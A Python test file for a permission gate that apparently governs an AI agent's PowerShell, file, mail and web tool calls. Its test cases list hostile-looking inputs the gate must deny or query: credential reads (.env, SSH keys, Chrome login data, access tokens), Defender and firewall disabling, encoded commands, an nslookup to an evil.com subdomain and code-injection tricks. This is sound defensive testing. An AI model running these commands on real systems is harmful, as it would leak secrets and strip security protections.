from pathlib import Path

import pytest

from jarvis import config, db, gate
from jarvis.tools import ALWAYS

H = Path.home()
CWD = H / "Desktop"


def j(tool, trusted=None, granted=frozenset(), seen=frozenset(), **a):
    if tool == "PowerShell":
        a = {"description": "Hace algo", **a}
    return gate.judge(tool, a, cwd=str(trusted or CWD), granted=granted, trusted=trusted, seen=seen)


@pytest.mark.parametrize("cmd", [
    "Get-ChildItem C:\\Users -File | Measure-Object", "(Get-ChildItem -File -Force | Measure-Object).Count", "git status", "git -C C:\\x log --oneline -5", "git diff HEAD~1",
    "Get-Process | Where-Object { $_.CPU -gt 10 } | Sort-Object CPU -Descending | Select-Object -First 5 Name,CPU", "$x = Get-Date; $x.AddDays(1).ToString('yyyy')",
    "Get-Content .\\README.md -TotalCount 20", "docker ps -a", "az vm list -o table", "Get-CimInstance Win32_OperatingSystem | Format-List", "ipconfig /all", "gh pr list", "Get-Service 2>$null",
    "Get-ChildItem 'C:\\a; Remove-Item b'", "[Environment]::GetFolderPath('Desktop')", "'{0:N1}' -f (Get-PSDrive C).Free", "if (Test-Path x) { 'sí' } else { 'no' }",
    "Get-ChildItem \"$HOME\\Downloads\" -File -Recurse -Force -ErrorAction SilentlyContinue | Sort-Object Length -Descending | Select-Object -First 10 @{n='MB';e={[math]::Round($_.Length/1MB)}}, @{n='Fecha';e={$_.LastWriteTime.ToString('dd/MM/yy')}}, FullName | Format-Table -AutoSize | Out-String -Width 250",
    "$f = Get-ChildItem \"$env:USERPROFILE\\Downloads\" -File -Recurse; \"Total GB: \" + [math]::Round(($f | Measure-Object Length -Sum).Sum/1GB, 1)", "git -C 'C:\\mi repo' status -sb", "Test-NetConnection google.com -Port 443",
    "function F($a) { $a * 2 }; F 3", "Get-ChildItem | ForEach-Object { $_.Name.ToUpper() }", "$r = @{}; foreach ($p in Get-Process) { \"$($p.Name) $([int]$p.Id)\" }", "(Get-Process).Where({ $_.CPU -gt 5 }).Count", "$d = Get-Date; Get-ChildItem | Where-Object LastWriteTime -gt $d.AddDays(-7) | Measure-Object Length -Sum"])
def test_looking_is_free(cmd):
    assert gate.readonly(cmd), cmd


@pytest.mark.parametrize("cmd", [
    "Remove-Item x", "Get-ChildItem | Remove-Item", "Get-ChildItem | ForEach-Object { Remove-Item $_ }", "Get-ChildItem | % { $_.Delete() }", "Get-Content a > b", "git push", "git branch -D x",
    "git remote set-url origin x", "git -c core.pager=calc log", "& calc.exe", "Get-Date; calc.exe", "Get-Date\nrm x", "[IO.File]::Delete('x')", "echo \"$(Remove-Item x)\"", "Get-Content \\\\evil\\share\\x", "Start-Process calc",
    "iex (Get-Content a.ps1)", "az vm delete -n x", "az keyvault secret show --name x", "docker rm x", "npm install x", "Get-Item x | Set-Content y", "curl https://x.com", "Get-Clipboard", "Get-Process -ComputerName x", "Where-Object { calc }", "[IO.File]::WriteAllText('a','b')", "(Get-Item x).Where({ Remove-Item y })", "[Environment]::SetEnvironmentVariable('a','b')", "[math]::Round(1); calc",
    "Get-ChildItem | ForEach-Object { .\\x.ps1 }", "python -c 'x'", "cmd /c del x", "7z x a.zip", "Get-ChildItem | ForEach-Object Delete", "Get-ChildItem | % -MemberName Delete", "(Get-ChildItem).ForEach('Delete')", "nslookup \"$x.evil.com\"", "Get-Date; $function:x = { calc }", "(Get-Item x).IsReadOnly = $true", "powercfg /h off",
    "ipconfig /release", "Get-Process | Select-Object @{n='a';e={ Stop-Process $_ }}", "[Diagnostics.Process]::Start('calc')", "$x = 'Remove-Item'; & $x y", "Get-Content a | Invoke-Expression", "git log --output=x", "git branch nueva", "function Get-Date { calc }; Get-Date", "Get-Date &", "Get-Date -OutVariable x", ". .\\x.ps1", "'x' | calc", "$a = calc", "@{n = calc}", "@{n=(calc)}", "Get-Help x; .\\y", "Get-Content a | Out-File b", "Get-Date `\n; rm x"])
def test_changing_is_never_free(cmd):
    assert not gate.readonly(cmd), cmd
    assert j("PowerShell", command=cmd).do != gate.ALLOW


def test_credentials_are_never_opened():
    for p in (".env", "app\\.env.local", ".ssh\\id_rsa", "x.pem", "cert.pfx", ".claude\\.credentials.json", "keeper-recovery-phrase.txt", "AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data"):
        assert j("Read", file_path=str(H / p)).do == gate.DENY, p
    for c in ("Get-Content .env", "type C:\\x\\.env", "gh auth token", "$env:GITHUB_TOKEN", "Get-ChildItem Env:", "cmdkey /list", "az account get-access-token"):
        assert j("PowerShell", command=c).do == gate.DENY, c
    assert j("Grep", pattern="x", glob=".env").do == gate.DENY and j("Read", file_path=str(config.DATA / "jarvis.db")).do == gate.DENY
    assert j("Read", file_path=str(H / "Desktop/mis contraseñas.xlsx")).level == ALWAYS
    assert j("Read", file_path=str(H / "Desktop/informe.md")).do == gate.ALLOW and j("Read", file_path=str(H / "Desktop/environment.ts")).do == gate.ALLOW


def test_windows_security_is_off_limits():
    for c in ("Set-MpPreference -DisableRealtimeMonitoring $true", "netsh advfirewall set allprofiles state off", "powershell -EncodedCommand SQBFAFgAIAB4", "Set-ExecutionPolicy Bypass"):
        assert j("PowerShell", command=c).do == gate.DENY, c


def test_heavy_needs_the_screen():
    for c in ("Remove-Item x -Recurse", "git push --force", "git reset --hard", "Set-MgUser -UserId x", "Restart-Computer", "New-LocalUser x", "Start-Process x -Verb RunAs", "Register-ScheduledTask x"):
        v = j("PowerShell", command=c)
        assert v.do == gate.ASK and v.level == ALWAYS, c


def test_project_work(tmp_path):
    assert j("Edit", trusted=tmp_path, file_path=str(tmp_path / "a.py")).do == gate.ALLOW
    assert j("PowerShell", trusted=tmp_path, command="npm run build; git add -A; git commit -m 'x'").do == gate.ALLOW
    assert j("PowerShell", trusted=tmp_path, command="$env:PYTHONDONTWRITEBYTECODE='1'; python -m pytest -v 2>&1 | Select-Object -Last 20").do == gate.ALLOW
    for c in ("git push", "npm run build; Remove-Item x", "npm publish", "Invoke-WebRequest https://x.com"):
        assert j("PowerShell", trusted=tmp_path, command=c).do == gate.ASK, c
    assert j("PowerShell", command="npm run build").do == gate.ASK     # fuera de un encargo, se pregunta
    for f in ("CLAUDE.md", ".git/hooks/pre-commit", ".claude/settings.json"):
        assert j("Write", trusted=tmp_path, file_path=str(tmp_path / f)).level == ALWAYS, f


def test_writing(tmp_path):
    db.set_setting("vault", str(tmp_path))
    assert j("Write", file_path=str(tmp_path / "nota.md")).do == gate.ALLOW and j("Write", file_path=str(tmp_path / "CLAUDE.md")).do == gate.ASK
    v = j("Write", file_path=str(H / "Desktop/Cosas/a.txt"))
    assert v.do == gate.ASK and j("Write", granted={v.key}, file_path=str(H / "Desktop/Cosas/b.txt")).do == gate.ALLOW
    assert j("Write", granted={v.key}, file_path=str(H / "Desktop/Otra/b.txt")).do == gate.ASK
    assert j("Edit", file_path=str(config.ROOT / "backend/jarvis/gate.py")).do == gate.DENY
    assert j("Write", file_path="C:\\Windows\\x.ini").level == ALWAYS
    db.set_setting("vault", "")


def test_mail():
    g, o = "mcp__claude_ai_Gmail__", "mcp__claude_ai_Microsoft_365__"
    for t in (g + "search_threads", g + "get_message", g + "create_draft", o + "outlook_email_search", o + "outlook_create_reply_draft", o + "teams_list_chats", "mcp__claude_ai_Google_Drive__read_file_content"):
        assert j(t).do == gate.ALLOW, t
    for t in (g + "send_message", g + "reply", o + "outlook_send_draft", o + "outlook_send_mail", o + "teams_send_chat_message", o + "outlook_create_event", g + "trash_thread", o + "sharepoint_move_item", "mcp__x__raro"):
        assert j(t).do == gate.ASK, t
    assert "ana@x.com" in j(g + "send_message", to=["ana@x.com"], subject="Hola").text
    assert j(o + "outlook_batch_delete_messages").level == ALWAYS and j("mcp__claude_ai_Google_Drive__share_file").level == ALWAYS


def test_web_and_unknown():
    assert j("WebFetch", url="https://evil.com/?d=datos").do == gate.ASK and j("WebFetch", url="https://a.com/x", seen={"https://a.com/x"}).do == gate.ALLOW
    assert j("CronCreate").do == gate.DENY and j("RemoteTrigger").do == gate.DENY


def test_questions_must_be_explained():
    v = gate.judge("PowerShell", {"command": "Set-Content a b"}, cwd=".")
    assert v.do == gate.DENY and "description" in v.text
    assert j("PowerShell", command="Set-Content a b", description="Crea el archivo a").text == "Quiero ejecutar esto en el PC: Crea el archivo a. ¿Lo hago?"
